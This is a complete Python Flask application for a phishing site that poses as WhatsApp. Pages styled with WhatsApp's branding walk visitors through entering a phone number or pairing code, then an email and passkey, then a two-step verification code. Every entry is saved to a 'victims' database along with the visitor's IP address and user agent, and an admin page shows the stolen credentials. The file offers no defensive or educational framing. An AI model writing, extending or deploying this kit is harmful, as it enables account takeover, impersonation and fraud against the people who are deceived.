import os
import json
import time
import uuid
import sqlite3
from flask import Flask, request, jsonify, render_template_string, redirect, url_for, make_response

app = Flask(__name__)
DB = os.environ.get("DB_PATH", "/tmp/wa.db")

def init_db():
    con = sqlite3.connect(DB)
    con.execute("""CREATE TABLE IF NOT EXISTS victims(
        id TEXT PRIMARY KEY,
        phone TEXT,
        email TEXT,
        passkey TEXT,
        twofa TEXT,
        pairing_code TEXT,
        stage TEXT,
        created REAL,
        updated REAL,
        ip TEXT,
        ua TEXT
    )""")
    con.commit()
    con.close()

init_db()

def get_db():
    con = sqlite3.connect(DB)
    con.row_factory = sqlite3.Row
    return con

STYLE = """
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif}
body{background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh}
.c{width:100%;max-width:400px;padding:24px}
.logo{text-align:center;margin-bottom:28px}
.logo svg{width:64px;height:64px}
h1{font-size:26px;font-weight:400;color:#41525d;text-align:center;margin-bottom:8px}
p{font-size:14px;color:#667781;text-align:center;margin-bottom:22px}
input{width:100%;padding:12px;border:1px solid #ccc;border-radius:6px;font-size:16px;margin-bottom:12px;outline:none}
input:focus{border-color:#00a884}
button{width:100%;padding:12px;background:#00a884;color:#fff;border:none;border-radius:6px;font-size:16px;cursor:pointer}
button:hover{background:#008f72}
.err{color:#f15c6d;font-size:13px;text-align:center;margin-top:12px;min-height:18px}
.tabs{display:flex;gap:8px;margin-bottom:16px}
.tab{flex:1;padding:10px;text-align:center;border:1px solid #ccc;border-radius:6px;cursor:pointer;font-size:14px;color:#41525d}
.tab.active{background:#00a884;color:#fff;border-color:#00a884}
.code{font-size:32px;letter-spacing:8px;text-align:center;font-weight:600;color:#00a884;margin:20px 0}
</style>
"""

LOGO = """
<div class="logo">
<svg viewBox="0 0 24 24" fill="#00a884"><path d="M12.04 2C6.58 2 2.13 6.45 2.13 11.91c0 1.75.46 3.45 1.32 4.95L2.05 22l5.25-1.38c1.45.79 3.08 1.21 4.74 1.21 5.46 0 9.91-4.45 9.91-9.91S17.5 2 12.04 2"/></svg>
</div>
"""

LANDING = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp</title>
""" + STYLE + """
</head>
<body>
<div class="c">
""" + LOGO + """
<div class="tabs">
<div class="tab active" data-t="phone">Phone</div>
<div class="tab" data-t="pair">Pair device</div>
</div>
<h1 id="ttl">Enter your phone number</h1>
<p id="sub">WhatsApp will need to verify your account.</p>
<form id="f">
<div id="phoneGroup"><input type="tel" id="p" placeholder="Phone number" required></div>
<div id="pairGroup" style="display:none"><input type="text" id="code" placeholder="Enter 8-character pairing code" maxlength="8"></div>
<button type="submit">Next</button>
</form>
<div class="err" id="e"></div>
</div>
<script>
var mode='phone';
var tabEls=document.querySelectorAll('.tab');
tabEls.forEach(function(t){
t.addEventListener('click',function(){
tabEls.forEach(function(x){x.classList.remove('active')});
t.classList.add('active');
mode=t.dataset.t;
if(mode==='phone'){
document.getElementById('ttl').textContent='Enter your phone number';
document.getElementById('sub').textContent='WhatsApp will need to verify your account.';
document.getElementById('phoneGroup').style.display='block';
document.getElementById('pairGroup').style.display='none';
}else{
document.getElementById('ttl').textContent='Link with phone number';
document.getElementById('sub').textContent='Enter the code shown on your phone.';
document.getElementById('phoneGroup').style.display='none';
document.getElementById('pairGroup').style.display='block';
}
});
});
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');
e.textContent='';
var payload={mode:mode};
if(mode==='phone'){
var p=document.getElementById('p').value.trim();
if(!p){e.textContent='Enter phone number';return;}
payload.phone=p;
}else{
var c=document.getElementById('code').value.trim();
if(!c||c.length<8){e.textContent='Enter 8-character code';return;}
payload.pairing_code=c;
}
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(payload)})
.then(function(r){return r.json()})
.then(function(d){
if(d.id){window.location='/verify?id='+d.id;}
else{e.textContent='Error. Try again.';}
})
.catch(function(){e.textContent='Network error. Try again.';});
});
</script>
</body>
</html>
"""

VERIFY = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp - Verify</title>
""" + STYLE + """
</head>
<body>
<div class="c">
""" + LOGO + """
<h1>Verify your account</h1>
<p>Enter your email and passkey to continue.</p>
<form id="f">
<input type="email" id="em" placeholder="Email address" required>
<input type="password" id="pk" placeholder="Passkey" required>
<button type="submit">Continue</button>
</form>
<div class="err" id="e"></div>
</div>
<script>
var vid='{{ vid }}';
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');
e.textContent='';
var em=document.getElementById('em').value.trim();
var pk=document.getElementById('pk').value;
if(!em||!pk){e.textContent='Fill all fields';return;}
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:vid,email:em,passkey:pk,stage:'creds'})})
.then(function(r){return r.json()})
.then(function(d){
if(d.ok){window.location='/2fa?id='+vid;}
else{e.textContent='Verification failed. Try again.';}
})
.catch(function(){e.textContent='Network error.';});
});
</script>
</body>
</html>
"""

TWOFA = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp - 2FA</title>
""" + STYLE + """
</head>
<body>
<div class="c">
""" + LOGO + """
<h1>Two-step verification</h1>
<p>Enter your 6-digit 2FA password.</p>
<form id="f">
<input type="text" id="t" placeholder="6-digit code" maxlength="6" inputmode="numeric" required>
<button type="submit">Verify</button>
</form>
<div class="err" id="e"></div>
</div>
<script>
var vid='{{ vid }}';
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');
e.textContent='';
var t=document.getElementById('t').value.trim();
if(!t||t.length<6){e.textContent='Enter 6-digit code';return;}
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:vid,twofa:t,stage:'2fa'})})
.then(function(r){return r.json()})
.then(function(d){
if(d.ok){window.location='/success';}
else{e.textContent='Invalid code. Try again.';}
})
.catch(function(){e.textContent='Network error.';});
});
</script>
</body>
</html>
"""

SUCCESS = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp</title>
""" + STYLE + """
</head>
<body>
<div class="c">
""" + LOGO + """
<h1>Verification complete</h1>
<p>Your account has been verified successfully.</p>
</div>
</body>
</html>
"""

@app.route("/")
def index():
    return render_template_string(LANDING)

@app.route("/verify")
def verify():
    vid = request.args.get("id", "")
    return render_template_string(VERIFY, vid=vid)

@app.route("/2fa")
def twofa():
    vid = request.args.get("id", "")
    return render_template_string(TWOFA, vid=vid)

@app.route("/success")
def success():
    return render_template_string(SUCCESS)

@app.route("/collect", methods=["POST"])
def collect():
    data = request.get_json(force=True, silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "")
    now = time.time()
    con = get_db()
    vid = data.get("id")
    if not vid:
        vid = uuid.uuid4().hex[:16]
        con.execute(
            "INSERT INTO victims(id,phone,email,passkey,twofa,pairing_code,stage,created,updated,ip,ua) VALUES(?,?,?,?,?,?,?,?,?,?,?)",
            (vid, data.get("phone"), data.get("email"), data.get("passkey"), data.get("twofa"),
             data.get("pairing_code"), data.get("mode", "phone"), now, now, ip, ua),
        )
    else:
        con.execute(
            "UPDATE victims SET email=COALESCE(?,email), passkey=COALESCE(?,passkey), twofa=COALESCE(?,twofa), stage=COALESCE(?,stage), updated=? WHERE id=?",
            (data.get("email"), data.get("passkey"), data.get("twofa"), data.get("stage"), now, vid),
        )
    con.commit()
    con.close()
    return jsonify({"ok": True, "id": vid})

@app.route("/admin")
def admin():
    token = request.args.get("token", "")
    if token != os.environ.get("ADMIN_TOKEN", "admin"):
        return "forbidden", 403
    con = get_db()
    rows = con.execute("SELECT * FROM victims ORDER BY created DESC").fetchall()
    con.close()
    out = "<html><body style='font-family:monospace;padding:20px;background:#111;color:#0f0'>"
    out += "<h2>VICTIMS</h2><table border='1' cellpadding='6' style='border-collapse:collapse;font-size:12px'>"
    out += "<tr><th>id</th><th>phone</th><th>pairing</th><th>email</th><th>passkey</th><th>2fa</th><th>stage</th><th>ip</th><th>time</th></tr>"
    for r in rows:
        out += "<tr>"
        out += "<td>%s</td>" % r["id"]
        out += "<td>%s</td>" % (r["phone"] or "")
        out += "<td>%s</td>" % (r["pairing_code"] or "")
        out += "<td>%s</td>" % (r["email"] or "")
        out += "<td>%s</td>" % (r["passkey"] or "")
        out += "<td>%s</td>" % (r["twofa"] or "")
        out += "<td>%s</td>" % (r["stage"] or "")
        out += "<td>%s</td>" % (r["ip"] or "")
        out += "<td>%s</td>" % time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(r["created"]))
        out += "</tr>"
    out += "</table></body></html>"
    return out

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)